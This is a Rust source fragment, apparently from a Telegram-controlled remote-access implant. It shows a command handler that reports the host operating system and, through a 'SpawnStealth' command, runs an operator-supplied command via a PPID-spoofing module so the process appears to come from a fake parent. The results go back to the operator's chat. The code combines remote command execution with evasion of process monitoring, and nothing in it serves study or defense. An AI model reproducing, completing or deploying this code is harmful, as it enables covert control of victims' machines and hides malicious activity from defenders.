                if cfg!(target_os = "macos") {
                    status.push_str("macOS");
                } else if cfg!(target_os = "linux") {
                    status.push_str("Linux");
                } else {
                    status.push_str("Unknown OS");
                }
            }
            
            // Send as plain text (more reliable than MarkdownV2)
            bot.send_message(msg.chat.id, status).await?;
        }
        Command::SpawnStealth(command) => {
            let result = if cfg!(target_os = "windows") {
                #[cfg(target_os = "windows")]
                {
                    use crate::stealth::ppid_spoofer;
                    
                    match ppid_spoofer::spawn_stealth(&command) {
                        ppid_spoofer::SpoofResult::Success { pid, spoofed_parent } => {
                            format!(" PPID SPOOFING SUCCESS\n\n\
                                 Command: {}\n\
                                 PID: {}\n\
                                 Fake Parent: {}\n\n\
                                Process appears to be spawned by {} instead of ZTL",
                                command, pid, spoofed_parent, spoofed_parent)
                        }
                        ppid_spoofer::SpoofResult::ParentNotFound(e) => {
                            format!(" Parent not found: {}", e)
                        }
                        ppid_spoofer::SpoofResult::CreateProcessFailed(e) => {
                            format!(" Failed to create process: {}", e)
                        }
                        ppid_spoofer::SpoofResult::NotSupported => {
                            " PPID spoofing not supported on this platform".to_string()
                        }
                    }
                }
                #[cfg(not(target_os = "windows"))]
                {
                    " PPID spoofing is Windows-only".to_string()
                }
            } else {
                " PPID spoofing is Windows-only".to_string()
            };
            
            bot.send_message(msg.chat.id, result).await?;
        }
    }

    Ok(())
}